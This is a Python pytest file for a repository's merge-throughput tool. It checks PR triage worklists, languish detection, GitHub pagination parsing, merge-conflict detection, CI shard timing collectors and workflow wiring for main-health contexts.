    row = _row(_pr(5190), conflict=False,
               dead_weight={5190: "#3405 (close_failed_at on main)"})
    assert mt.validate_triage_rows([row], total_count=1, min_population=1) == []
    row["superseded_by"] = "#9999 (a total lie)"
    assert any("does not match the verified evidence" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))


def test_validate_rejects_a_blank_conflicted_path():
    row = mt.build_triage_row(_pr(), conflict=True, conflicted_paths=[""])
    assert any("non-empty strings" in e
               for e in mt.validate_triage_rows([row], total_count=1,
                                                min_population=1))


def test_validate_rejects_a_bogus_session_owner():
    for bogus in ("session:totally-bogus", "session:branch", "session:",
                  "session:session"):
        row = mt.build_triage_row(
            _pr(), conflict=False, owner=bogus,
            owner_evidence="branch=branch; session=0123456789abcdef; first_msg=m")
        assert any("owner is not the session cited" in e
                   for e in mt.validate_triage_rows([row], total_count=1,
                                                    min_population=1)), bogus


def test_no_languish_bucket_and_classification_must_agree():
    """A second classification column must not be a second hiding channel."""
    base = {"number": 0, "bucket": "eligible", "conflict": False,
            "superseded_by": mt.UNKNOWN, "moved_in_window": True}
    items = [dict(base, number=i) for i in range(10)]
    items.append(dict(base, number=10, classification="draft",
                      moved_in_window=False))
    payload = {"items": items, "total_count": 11, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"], require_complete=True) == 2


def test_open_pr_total_pins_the_endpoint(monkeypatch):
    """A `rel=last` from another resource must not be read as the total."""
    def foreign(cmd, **kwargs):
        return SimpleNamespace(
            returncode=0,
            stdout=('HTTP/2.0 200 OK\n'
                    'Link: <https://api.github.com/repositories/9/issues'
                    '?per_page=1&page=7>; rel="last"\n'),
            stderr="")
    monkeypatch.setattr(mt.subprocess, "run", foreign)
    assert mt.open_pr_total() == mt.UNKNOWN

    def ours(cmd, **kwargs):
        return SimpleNamespace(
            returncode=0,
            stdout=('HTTP/2.0 200 OK\n'
                    'Link: <https://api.github.com/repositories/9/pulls'
                    '?state=open&per_page=1&page=164>; rel="last"\n'),
            stderr="")
    monkeypatch.setattr(mt.subprocess, "run", ours)
    assert mt.open_pr_total() == 164

    # A `/pulls?` inside a QUERY VALUE is not the pulls collection, and a
    # `page=` inside a param value is not the pagination page.
    def sneaky(cmd, **kwargs):
        return SimpleNamespace(
            returncode=0,
            stdout=('HTTP/2.0 200 OK\n'
                    'Link: <https://api.github.com/repositories/9/issues'
                    '?x=/pulls?&page=7>; rel="last"\n'
                    'Link: <https://api.github.com/repositories/9/pulls'
                    '?per_page=1&x=/pulls?page=3&page=164>; rel="last"\n'),
            stderr="")
    monkeypatch.setattr(mt.subprocess, "run", sneaky)
    assert mt.open_pr_total() == 164


def test_owner_evidence_absent_is_empty_never_the_author(tmp_path):
    missing = tmp_path / "nope.json"
    assert mt.load_triage_owner_evidence(missing) == {}
    bad = tmp_path / "bad.json"
    bad.write_text("{not json")
    assert mt.load_triage_owner_evidence(bad) == {}
    as_list = tmp_path / "list.json"
    as_list.write_text(_json.dumps(
        [{"number": 7, "owner": "session:abc", "owner_evidence": "branch=x"}]))
    assert mt.load_triage_owner_evidence(as_list)[7]["owner"] == "session:abc"
    as_dict = tmp_path / "dict.json"
    as_dict.write_text(_json.dumps(
        {"8": {"owner": "session:def", "owner_evidence": "branch=y"}}))
    assert mt.load_triage_owner_evidence(as_dict)[8]["owner"] == "session:def"


def test_tool_runs_under_the_documented_system_python3_for_triage():
    """The §11 commands are `python3 tools/…`; a 3.10+-only builtin in the triage
    path crashes at exec — exit 1, the contract's MISS. Exercise it there."""
    py = "/usr/bin/python3"
    if not Path(py).exists():
        pytest.skip("no system python3")
    script = (
        "import sys; sys.path.insert(0, 'tools')\n"
        "import merge_throughput as mt\n"
        "mt.live_main_sha = lambda: 'deadbeef'\n"
        "mt._ensure_object = lambda s: True\n"
        "mt.merge_tree_conflict_detail = lambda *a: (False, [])\n"
        "out = mt.collect_triage_conflicts([{'number': 1, 'head': {'sha': 'a'}}])\n"
        "assert out == {1: (False, [])}, out\n"
        "print('TRIAGE_OK')\n"
    )
    result = subprocess.run([py, "-c", script], capture_output=True, text=True,
                            cwd=ROOT)
    assert result.returncode == 0, result.stderr
    assert "TRIAGE_OK" in result.stdout, result.stdout + result.stderr
    assert "TypeError" not in result.stderr


def test_committed_worklist_validates_and_reconciles():
    # NO skipif: deleting the artifact must FAIL this test, not silently skip it.
    assert WORKLIST_JSON.exists(), "the Task 5 worklist artifact must be committed"
    payload = _json.loads(WORKLIST_JSON.read_text())
    rows = payload["rows"]
    assert payload["total_count"] == len(rows)
    assert payload["bucket_order"] == list(mt.BUCKET_ORDER)
    assert mt.validate_triage_rows(rows, total_count=payload["total_count"]) == []
    counts = {}
    for row in rows:
        counts[row["bucket"]] = counts.get(row["bucket"], 0) + 1
    assert sum(counts.values()) == payload["total_count"]
    assert set(counts) <= set(mt.BUCKET_ORDER)
    assert all(row["owner"] != mt.FLEET_AUTHOR_LOGIN for row in rows)


def test_committed_worklist_findings_are_derivable():
    """Every `findings` value a reader depends on must be recomputable from the
    committed rows/evidence — a curated finding is an unverifiable one."""
    payload = _json.loads(WORKLIST_JSON.read_text())
    rows = payload["rows"]
    findings = payload["findings"]
    paths = {}
    for row in rows:
        if row["bucket"] != "conflicting":
            continue
        for path in row["conflicted_paths"]:
            paths[path] = paths.get(path, 0) + 1
    assert findings["conflict_artifact_paths"] == dict(
        sorted(paths.items(), key=lambda kv: (-kv[1], kv[0])))
    assert findings["conflict_artifact_paths_total"] == sum(paths.values())
    assert findings["conflict_artifact_paths_scope"] == (
        "rows in the conflicting bucket")
    evidence = _json.loads(OWNER_EVIDENCE_JSON.read_text())
    tiers = {}
    for item in evidence:
        tiers[item["tier"]] = tiers.get(item["tier"], 0) + 1
    assert findings["owner_tiers"] == tiers
    assert sum(tiers.values()) == len(rows)
    assert findings["terminal_d5"] == sorted(mt.TERMINAL_D5)
    assert findings["guard_surface_in_d12"] == sorted(mt.HARD_STOP_D12)
    assert findings["dead_weight_evidence"] == {
        str(k): v for k, v in mt.DEAD_WEIGHT_EVIDENCE.items()}
    # A reclassified PR must NOT sit in the bucket it was reclassified out of.
    by_number = {r["number"]: r for r in rows}
    assert by_number[5196]["bucket"] == "conflicting"
    assert 5196 not in mt.TERMINAL_D5
    assert by_number[5460]["bucket"] == "draft"
    assert 5460 not in mt.DEAD_WEIGHT_EVIDENCE
    # The markdown's per-bucket headings must agree with the JSON.
    markdown = WORKLIST_JSON.with_suffix(".md").read_text()
    counts = {}
    for row in rows:
        counts[row["bucket"]] = counts.get(row["bucket"], 0) + 1
    for bucket, count in counts.items():
        assert f"## {bucket} ({count})" in markdown, (bucket, count)
    # Every markdown row cell must equal the JSON row (evidence may be
    # truncated in the table, so it is compared as a PREFIX of the JSON value —
    # a blank or shortened cell is rejected, never silently accepted).
    tier_by_number = {e["number"]: e["tier"] for e in
                      _json.loads(OWNER_EVIDENCE_JSON.read_text())}
    parsed = 0
    for line in markdown.split("\n"):
        match = re.match(r"\| #(\d+) \|", line)
        if not match:
            continue
        parsed += 1
        cells = [c.strip() for c in line.strip().strip("|").split(" | ")]
        number = int(match.group(1))
        row = by_number[number]
        assert cells[2].strip("`") == row["owner"]
        evidence = cells[3]
        assert " *(" in evidence, "the table must carry the tier suffix"
        assert evidence.rstrip().endswith("*")
        tier = evidence[evidence.rindex(" *(") + 3:-2]
        assert tier == tier_by_number[number], (number, tier)
        evidence = evidence[:evidence.rindex(" *(")].rstrip()
        assert evidence, f"row {number}: the markdown evidence cell is empty"
        assert row["owner_evidence"].startswith(evidence.rstrip("…").rstrip("."))
        assert cells[4] == str(row["conflict"])
        assert cells[5] == row["superseded_by"]
        assert cells[6] == str(row["owning_issue"])
    assert parsed == len(rows), "every worklist row must appear in the markdown"
    # And every row must be the row the COMMITTED evidence file produces.
    evidence = {e["number"]: e for e in
                _json.loads(OWNER_EVIDENCE_JSON.read_text())}
    for row in rows:
        assert row["owner"] == (evidence[row["number"]].get("owner")
                                or mt.UNKNOWN)
        assert row["owner_evidence"] == (
            evidence[row["number"]].get("owner_evidence") or mt.UNKNOWN)
        row_surface, row_stale = mt.surface_from_evidence(
            row["surface_evidence"])
        assert row["bucket"] == mt.classify_bucket(
            row["number"], draft=row["draft"], conflict=row["conflict"],
            surface=row_surface, stale=row_stale,
            hard_stop=mt.HARD_STOP_D12, terminal=mt.TERMINAL_D5,
            dead_weight=mt.DEAD_WEIGHT_EVIDENCE)


def test_committed_worklist_carries_the_three_rail_classes():
    """The artifact must bucket the rail's refusal classes, not just the plan's
    ownership taxonomy: a stale GREEN surface is `re_measure`, a red/pending
    surface is `blocked`, and only a fresh green is `eligible`."""
    payload = _json.loads(WORKLIST_JSON.read_text())
    rows = payload["rows"]
    for row in rows:
        surface, stale = mt.surface_from_evidence(row["surface_evidence"])
        assert surface != mt.UNKNOWN, row["number"]
        if row["bucket"] == "re_measure":
            assert surface == mt.SURFACE_GREEN and stale is True, row["number"]
            assert ("base_red_started=" in row["surface_evidence"]
                    or "merge_ref_base=" in row["surface_evidence"])
        if row["bucket"] == "blocked":
            assert surface in (mt.SURFACE_RED, mt.SURFACE_PENDING)
        if row["bucket"] == "eligible":
            assert surface == mt.SURFACE_GREEN and stale is False
    findings = payload["findings"]
    assert findings["re_measure_prs"] == sorted(
        r["number"] for r in rows if r["bucket"] == "re_measure")
    assert findings["blocked_prs"] == sorted(
        r["number"] for r in rows if r["bucket"] == "blocked")
    owned = sum(1 for r in rows
                if r["bucket"] not in ("re_measure", "blocked", "eligible"))
    assert (len(findings["re_measure_prs"]) + len(findings["blocked_prs"])
            + owned == payload["total_count"])


def test_committed_no_languish_records_its_window():
    assert NO_LANG_JSON.exists(), "the S15 snapshot must be committed"
    payload = _json.loads(NO_LANG_JSON.read_text())
    assert payload["read_ok"] is True
    assert payload["incomplete_results"] is False
    assert payload["window_days"] > 0
    assert payload["window_start"] < payload["window_end"]
    assert len(payload["items"]) == payload["total_count"]
    # NOT require_fresh: the artifact is a FROZEN point-in-time snapshot, so a
    # clock-relative freshness gate would make this test fail on a date, not on
    # a code change. The window arithmetic is asserted instead.
    start = datetime.fromisoformat(payload["window_start"].replace("Z", "+00:00"))
    end = datetime.fromisoformat(payload["window_end"].replace("Z", "+00:00"))
    verified = datetime.fromisoformat(payload["verified_at"].replace("Z", "+00:00"))
    assert (end - start).days == payload["window_days"]
    assert end == verified
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"],
                     require_complete=True) == 0


def test_no_languish_rejects_a_flag_that_disagrees_with_the_bucket():
    """A flag on a LOWER-precedence bucket must not hide a languishing PR."""
    row = {"number": 0, "bucket": "eligible", "draft": False,
           "hard_stop": False, "terminal_decision": False,
           "conflict": False, "superseded_by": mt.UNKNOWN,
           "surface_evidence": FRESH_EVIDENCE,
           "moved_in_window": True}
    items = [dict(row, number=i) for i in range(10)]
    items.append(dict(row, number=10, moved_in_window=False, draft=True))
    payload = {"items": items, "total_count": 11, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"], require_complete=True) == 2
    # A HIGHER-precedence bucket may legitimately carry a true flag: a
    # hard_stop row that is ALSO a draft is excluded by its bucket, and the
    # draft flag on it must NOT be rejected as an inconsistency.
    rows = [dict(row, number=i) for i in range(1, 11)]
    hs = dict(row, number=5136, bucket="hard_stop", hard_stop=True,
              draft=True, moved_in_window=False)
    payload2 = {"items": [*rows, hs], "total_count": 11, "read_ok": True,
                "window_days": 7}
    assert run_check("no-languish", json=payload2,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"], require_complete=True) == 0


def test_no_languish_task5_schema_requires_a_window():
    items = [{"number": i, "bucket": "eligible", "draft": False,
              "hard_stop": False, "terminal_decision": False,
              "conflict": False, "moved_in_window": True} for i in range(11)]
    payload = {"items": items, "total_count": 11, "read_ok": True}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"], require_complete=True) == 2


def test_no_languish_refuses_a_label_that_is_not_the_first_match():
    """The exclusion label is self-declared; it must BE the first match."""
    liars = [{"number": 0, "bucket": "eligible", "draft": False,
              "hard_stop": False, "terminal_decision": False,
              "conflict": False, "moved_in_window": True} for _ in range(11)]
    liars.append({"number": 99, "bucket": "draft", "draft": False,
                  "hard_stop": False, "terminal_decision": False,
                  "conflict": False, "moved_in_window": False})
    payload = {"items": liars, "total_count": 12, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"], require_complete=True) == 2


def test_no_languish_allows_overlapping_superseded_by_on_a_higher_bucket():
    """A hard_stop row may also carry dead-weight evidence; it is still
    excluded by its own bucket, and the marker must not refuse the record."""
    rows = [{"number": i, "bucket": "eligible", "draft": False,
             "hard_stop": False, "terminal_decision": False,
             "conflict": False, "superseded_by": mt.UNKNOWN,
             "surface_evidence": FRESH_EVIDENCE,
             "moved_in_window": True} for i in range(1, 11)]
    rows.append({"number": 5136, "bucket": "hard_stop", "draft": False,
                 "hard_stop": True, "terminal_decision": False,
                 "conflict": False, "superseded_by": "#3405 (landed)",
                 "moved_in_window": False})
    payload = {"items": rows, "total_count": 11, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"], require_complete=True) == 0


def test_committed_no_languish_snapshot_matches_the_worklist():
    """The S15 snapshot must be the worklist rows plus `moved_in_window` — a
    hand-edited `bucket` in the snapshot is otherwise invisible."""
    worklist = {r["number"]: r for r in
                _json.loads(WORKLIST_JSON.read_text())["rows"]}
    snapshot = _json.loads(NO_LANG_JSON.read_text())["items"]
    assert len(snapshot) == len(worklist)
    for item in snapshot:
        row = worklist[item["number"]]
        assert isinstance(item.get("moved_in_window"), bool)
        for key, value in row.items():
            assert item[key] == value, (item["number"], key)


def test_no_languish_superseded_by_outside_dead_weight_is_2():
    """`superseded_by` on a bucket that FOLLOWS dead_weight is inconsistent:
    the row's first match should have been dead_weight."""
    items = [{"number": i, "bucket": "eligible", "draft": False,
              "hard_stop": False, "terminal_decision": False,
              "conflict": False, "moved_in_window": False,
              "superseded_by": mt.UNKNOWN} for i in range(11)]
    items.append({"number": 11, "bucket": "eligible", "draft": False,
                  "hard_stop": False, "terminal_decision": False,
                  "conflict": False, "moved_in_window": False,
                  "superseded_by": "a total lie: landed in #0"})
    payload = {"items": items, "total_count": 12, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload, exclude=["superseded_by"],
                     require_complete=True) == 2


def test_no_languish_nonpositive_window_days_is_2():
    payload = _languish_payload(0)
    payload["window_days"] = 0
    assert run_check("no-languish", json=payload,
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"],
                     require_complete=True) == 2


def test_merge_tree_conflict_detail_parses_paths_and_never_prose():
    """The conflicted paths are lines[1:] up to the first blank line."""
    def fake_run(cmd, **kwargs):
        if cmd[:2] == ["git", "rev-parse"]:
            return SimpleNamespace(returncode=0, stdout="sha\n", stderr="")
        assert cmd[:2] == ["git", "merge-tree"], cmd
        return SimpleNamespace(returncode=1, stdout=(
            "treeoid\n"
            "config/ci-surfaces.yml\n"
            "tools/ci_selection.py\n"
            "\n"
            "Auto-merging config/ci-surfaces.yml\n"
            "CONFLICT (content): Merge conflict in config/ci-surfaces.yml\n"
        ), stderr="")

    monkeypatch = pytest.MonkeyPatch()
    monkeypatch.setattr(mt.subprocess, "run", fake_run)
    try:
        conflict, paths = mt.merge_tree_conflict_detail(ROOT, "main", "branch")
    finally:
        monkeypatch.undo()
    assert conflict is True
    assert paths == ["config/ci-surfaces.yml", "tools/ci_selection.py"]


def test_merge_tree_conflict_detail_clean_and_unknown():
    def clean_run(cmd, **kwargs):
        if cmd[:2] == ["git", "rev-parse"]:
            return SimpleNamespace(returncode=0, stdout="sha\n", stderr="")
        return SimpleNamespace(returncode=0, stdout="treeoid\n", stderr="")

    monkeypatch = pytest.MonkeyPatch()
    monkeypatch.setattr(mt.subprocess, "run", clean_run)
    try:
        assert mt.merge_tree_conflict_detail(ROOT, "main", "branch") == (False, [])
    finally:
        monkeypatch.undo()

    def missing_run(cmd, **kwargs):
        return SimpleNamespace(returncode=1, stdout="", stderr="no ref")

    monkeypatch.setattr(mt.subprocess, "run", missing_run)
    try:
        # A missing ref is UNKNOWN, never "no conflict".
        assert mt.merge_tree_conflict_detail(ROOT, "main", "branch") == (
            mt.UNKNOWN, [])
    finally:
        monkeypatch.undo()


def test_5196_is_conflicting_not_terminal():
    """The plan's E5 claim that #5196 asserts the opposite contract does not
    reproduce: its own body places the state on `:Source` (what main says)."""
    row = mt.build_triage_row(_pr(5196, branch="feat/3998-raw-absent-state"),
                              conflict=True)
    assert row["bucket"] == "conflicting"
    assert row["terminal_decision"] is False


def test_cli_triage_live_emits_the_reconcilable_envelope(monkeypatch, capsys):
    """`--triage` (no --emit) must reconcile against the ENUMERATION total."""
    prs = [{"number": i, "draft": False, "title": f"x (#{i})",
            "head": {"ref": f"fix/{i}-x"}} for i in range(1, 13)]
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: prs)
    monkeypatch.setattr(mt, "collect_triage_conflicts",
                        lambda *a, **k: {i: (False, []) for i in range(1, 13)})
    monkeypatch.setattr(mt, "collect_triage_stale_surface",
                        lambda *a, **k: {i: FRESH_EVIDENCE for i in range(1, 13)})
    monkeypatch.setattr(mt, "open_pr_total", lambda: 12)
    monkeypatch.setattr(mt, "load_triage_owner_evidence", lambda *a, **k: {})
    assert mt._cli_triage([]) == 0
    payload = _json.loads(capsys.readouterr().out)
    assert payload["total_count"] == 12
    assert payload["bucket_order"] == list(mt.BUCKET_ORDER)
    assert all(r["bucket"] == "eligible" for r in payload["rows"])


def test_cli_triage_refuses_a_failed_conflict_sweep_through_main(monkeypatch):
    prs = [{"number": i, "draft": False, "title": f"x (#{i})",
            "head": {"ref": f"fix/{i}-x"}} for i in range(1, 13)]
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: prs)
    monkeypatch.setattr(mt, "collect_triage_conflicts", lambda *a, **k: None)
    assert mt._cli_triage([]) == 2


# ---------------------------------------------------------------------------
# Task 4b (#5215 M8): live shard-balance + durations-map collectors.
#
# The instrument already owns the exit-code contract for these checks; these
# tests pin the DATA SOURCE — `shard-balance` is observed Jobs-API wall time
# (never the map), `durations-map`'s age comes from `durations_captured_at`, and
# an absent collector observation is UNKNOWN, never "no divergence".
# ---------------------------------------------------------------------------


def test_job_wall_seconds_defers_to_the_jobs_api_timestamps():
    assert mt._job_wall_seconds({
        "started_at": "2026-09-27T16:00:00Z",
        "completed_at": "2026-09-27T16:01:00Z",
    }) == 60.0
    assert mt._job_wall_seconds({"started_at": None, "completed_at": None}) is None


def test_collect_shard_balance_uses_observed_wall_time(monkeypatch):
    import ci_timing

    # #6135: the collector refuses a family that is not the CONFIGURED shard
    # set, so this unit test states the set it is exercising (two legs) rather
    # than depending on the repo's current `fast_shards`.
    monkeypatch.setattr(mt, "_configured_shard_set", lambda: {"a", "b"})
    monkeypatch.setattr(ci_timing, "pick_run", lambda repo: "4242")
    monkeypatch.setattr(ci_timing, "fetch_jobs", lambda repo, run_id: [
        {"name": "test (a)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:36:30Z"},
        {"name": "test (b)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:26:47Z"},
    ])
    payload = mt.collect_shard_balance()
    assert payload["legs"]["a"]["wall_seconds"] == 2190.0
    assert payload["legs"]["b"]["wall_seconds"] == 1607.0
    # the observed split is 9.72 min — NOT the map's 0.00 min
    assert round(payload["shard_imbalance_minutes"], 2) == 9.72
    assert mt.run_check("shard-balance", json=payload, max=3) == 1


def test_collect_shard_balance_requires_both_legs(monkeypatch):
    import ci_timing

    monkeypatch.setattr(mt, "_configured_shard_set", lambda: {"a", "b"})
    monkeypatch.setattr(ci_timing, "pick_run", lambda repo: "4242")
    monkeypatch.setattr(ci_timing, "fetch_jobs", lambda repo, run_id: [
        {"name": "test (a)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:36:30Z"},
    ])
    assert mt.collect_shard_balance() == {}


def test_collect_shard_balance_refuses_a_partial_family(monkeypatch):
    """#6135: a truncated Jobs-API read must be UNKNOWN, not a measurement
    taken over 2 of the configured 9 shards (that under-reports max(shard))."""
    import ci_timing

    monkeypatch.setattr(mt, "_configured_shard_set", lambda: set("abcdefghi"))
    monkeypatch.setattr(ci_timing, "pick_run", lambda repo: "4242")
    monkeypatch.setattr(ci_timing, "fetch_jobs", lambda repo, run_id: [
        {"name": "test (a)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:36:30Z"},
        {"name": "test (b)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:26:47Z"},
    ])
    assert mt.collect_shard_balance() == {}


def test_collect_shard_balance_fails_closed_when_config_is_unreadable(monkeypatch):
    """#6135: an UNREADABLE config must not skip the completeness check — that
    would measure whatever page of jobs was fetched and under-report max(shard)
    in exactly the degraded environment the guard exists for."""
    import ci_timing

    monkeypatch.setattr(mt, "_configured_shard_set", lambda: None)
    monkeypatch.setattr(ci_timing, "pick_run", lambda repo: "4242")
    monkeypatch.setattr(ci_timing, "fetch_jobs", lambda repo, run_id: [
        {"name": "test (a)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:36:30Z"},
        {"name": "test (b)", "conclusion": "success",
         "started_at": "2026-09-27T16:00:00Z",
         "completed_at": "2026-09-27T16:26:47Z"},
    ])
    assert mt.collect_shard_balance() == {}


def test_shard_balance_check_requires_every_observed_leg_green():
    """#6135: the check must not validate two of nine shards. A 9-leg payload
    with a red shard outside a/b is a coverage failure, not a pass."""
    def leg(c):
        return {"conclusion": c, "wall_seconds": 300.0}
    nine = {ch: leg("success") for ch in "abcdefghi"}
    ok = {"shard_imbalance_minutes": 0.0, "legs": nine}
    assert mt.run_check("shard-balance", json=ok, max=3) == 0
    red_i = dict(ok, legs=dict(nine, i=leg("failure")))
    assert mt.run_check("shard-balance", json=red_i, max=3) == 2
    red_c = dict(ok, legs=dict(nine, c=leg("skipped")))
    assert mt.run_check("shard-balance", json=red_c, max=3) == 2


def test_diverged_duration_keys_flags_only_observed_overshoot():
    durations = {"test_a.py": 10.0, "test_b.py": 100.0, "test_c.py": 5.0}
    observed = {"test_a.py": 12.0, "test_b.py": 40.0}  # test_c not observed
    assert mt._diverged_duration_keys(durations, observed) == ["test_b.py"]


def test_collect_durations_map_reports_age_and_divergence(monkeypatch):
    import ci_selection

    now = mt.datetime.now(mt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    monkeypatch.setattr(ci_selection, "load_manifest", lambda: {
        "surfaces": {"core": ["test_a.py"]},
        "durations": {"test_a.py": 10.0},
        "durations_captured_at": now,
    })
    monkeypatch.setattr(mt, "_collector_observed_weights",
                        lambda: {"test_a.py": 12.0})
    payload = mt.collect_durations_map()
    assert payload["durations_map"]["sampled_keys"] == 1
    assert payload["durations_map"]["compared_keys"] == 1
    assert 0 <= payload["durations_map"]["age_days"] < 0.01
    assert payload["diverged"] == []
    assert mt.run_check("durations-map", json=payload, max_age_days=14) == 0


def test_collect_durations_map_absent_capture_age_is_unknown(monkeypatch):
    import ci_selection

    monkeypatch.setattr(ci_selection, "load_manifest", lambda: {
        "surfaces": {"core": ["test_a.py"]},
        "durations": {"test_a.py": 10.0},
    })
    monkeypatch.setattr(mt, "_collector_observed_weights", lambda: None)
    payload = mt.collect_durations_map()
    assert payload["durations_map"]["age_days"] is mt.UNKNOWN
    assert "diverged" not in payload, "an absent comparison must not read as clean"
    assert mt.run_check("durations-map", json=payload, max_age_days=14) == 2


def test_collect_durations_map_disjoint_keys_is_unknown(monkeypatch):
    """A non-empty observation that shares NO basename with the map compared
    ZERO keys; `diverged: []` would read as `0` — a false green on an
    unobserved read."""
    import ci_selection

    now = mt.datetime.now(mt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    monkeypatch.setattr(ci_selection, "load_manifest", lambda: {
        "surfaces": {"core": ["test_a.py"]},
        "durations": {"test_a.py": 10.0},
        "durations_captured_at": now,
    })
    monkeypatch.setattr(mt, "_collector_observed_weights",
                        lambda: {"test_other.py": 10.0})
    payload = mt.collect_durations_map()
    assert payload["durations_map"]["compared_keys"] == 0
    assert "diverged" not in payload
    assert mt.run_check("durations-map", json=payload, max_age_days=14) == 2


# ---------------------------------------------------------------------------
# Task 8 (#5215 D13) — the main-health signal for the five pull_request-only
# required contexts. Spec: plan §10 Task 8.
#
# These pin the WIRING (the deliverable) by parsing the workflow files: a
# check-run can only appear on `main` for a required context if ci.yml is
# callable and the job still answers to the context's name. They are hermetic
# (YAML + the module's own map), never a live read.
# ---------------------------------------------------------------------------

FIVE_MAIN_HEALTH_CONTEXTS = [
    "pricing-artifact",
    "docs",
    "test-isolation",
    "license-surface",
    "legal-e2e",
]
WORKFLOWS_DIR = ROOT / ".github" / "workflows"
MARKDOWNLINT_PRODUCER = ROOT / ".github" / "scripts" / "docs-markdownlint.sh"

#: The producer's ARGV invocation. It must START the command word (`xargs`), so the
#: header's quoted pre-#10265 form and the trailing `echo` that merely says "xargs
#: rewrites it" cannot satisfy the pin — anchoring here is what makes the finder
#: measure the command instead of a prose mention of one (#4449).
_XARGS_INVOCATION = re.compile(r"^\s*xargs\b")


def _load_workflow(name):
    import yaml  # third-party, not in the module's stdlib-only import set

    return yaml.safe_load((WORKFLOWS_DIR / name).read_text())


def _markdownlint_argv_consumer(producer_text: str | None = None) -> str:
    """The line that feeds the changed-markdown list to the linter as ARGV.

    #10265 moved the transport OUT of both `Markdownlint` steps' `run:` bodies and
    into `.github/scripts/docs-markdownlint.sh`, so the two tests that pin "the
    changed-markdown list is DATA, never shell text" (#4449) must read it THERE.
    Reading the step for it is what broke: the step's surviving mentions of
    `xargs` are prose in its comments ("NUL-delimited ARGV via xargs", "GNU xargs
    … rewrites it") and its `echo`, which is exactly why a bare `"xargs" in run`
    would stay green over a step that had lost the transport altogether.
    """
    text = (
        MARKDOWNLINT_PRODUCER.read_text(encoding="utf-8")
        if producer_text is None
        else producer_text
    )
    for line in text.splitlines():
        if _XARGS_INVOCATION.match(line):
            return line.strip()
    raise AssertionError(
        f"no xargs invocation in {MARKDOWNLINT_PRODUCER.name} — the changed-markdown "
        "list is no longer consumed as NUL-delimited ARGV (#4449)"
    )


def _assert_markdownlint_consumes_the_list_as_nul_argv(
    step_run: str, nul_path: str, producer_text: str | None = None
) -> None:
    """#4449/#10265: the list is DATA — a file of NUL-terminated names → ARGV.

    BOTH halves are pinned, because #10265 split the contract in two: the step
    hands the producer a `--files-from` FILE (the `xargs` call used to be inline
    here), and the producer feeds that file NUL-delimited on the linter's stdin.
    Pinning only the first half would go green on a producer that pasted the list
    into a command line, which is the injection #4449 closed.
    """
    assert ".github/scripts/docs-markdownlint.sh" in step_run, (
        "the `docs` lint steps must invoke the producer we own (#10265): the "
        "ARGV-transport half of this pin reads that script, so a step that "
        f"inlines something else is unpoliced here — {step_run!r}"
    )
    assert f'--files-from "$RUNNER_TEMP/{nul_path}"' in step_run, (
        "the changed-markdown list must reach the linter as a FILE, never as "
        f"text expanded into the command line (#4449) — {step_run!r}"
    )
    argv = _markdownlint_argv_consumer(producer_text)
    assert "xargs -0" in argv, (
        "the list must be consumed NUL-delimited, or any filename containing a "
        f"space or newline splits into two arguments (#4449) — {argv!r}"
    )
    assert "<" in argv, (
        "the list must arrive on STDIN from the file the step named, not be "
        f"expanded into the command line (#4449) — {argv!r}"
    )


def _on_block(workflow):
    # PyYAML reads the bare `on:` key as the boolean True.
    return workflow.get(True) if True in workflow else workflow.get("on")


def test_main_health_context_mapping_pins_the_real_reusable_name_shape():
    # GitHub names a reusable workflow's check runs `<caller job> / <called
    # job>` — verified live in this repo on `dashboard-js-tests`' node-ci call
    # (`dashboard-js-tests / unit-test`). The nightly emits `main-health / docs`,
    # NOT a bare `docs`; the mapping must resolve the prefixed shape.
    for ctx in FIVE_MAIN_HEALTH_CONTEXTS:
        assert mt.main_health_context(f"{mt.MAIN_HEALTH_CALLER} / {ctx}") == ctx
    # Negative control: an unknown called job is NOT silently mapped to a
    # context — it stays NO_MAIN_SIGNAL under its real name.
    unknown = f"{mt.MAIN_HEALTH_CALLER} / not-a-context"
    assert mt.main_health_context(unknown) == unknown
    # A bare name still resolves (non-reusable shape unchanged).
    assert mt.main_health_context("docs") == "docs"


def test_main_health_caller_matches_the_nightly_workflow_job():
    """The prefix constant must track the caller job's effective name."""
    jobs = _load_workflow("main-health-nightly.yml")["jobs"]
    assert "main-health" in jobs, "the caller job id must be `main-health`"
    job = jobs["main-health"]
    # Both the job id and its (optional) `name:` are the GitHub prefix source;
    # pin both so a rename of either cannot silently re-break the mapping.
    assert (job.get("name") or "main-health") == mt.MAIN_HEALTH_CALLER
    assert mt.MAIN_HEALTH_CALLER == "main-health"


def test_strict_main_gate_resolves_the_prefixed_main_health_name(monkeypatch):
    """Discriminating: the shape the reusable call actually emits resolves.

    Required `pricing-artifact`, run `main-health / pricing-artifact`: without
    the prefix-strip this is NO_MAIN_SIGNAL and (no observed success) exit 2.
    """
    prefixed = f"{mt.MAIN_HEALTH_CALLER} / pricing-artifact"
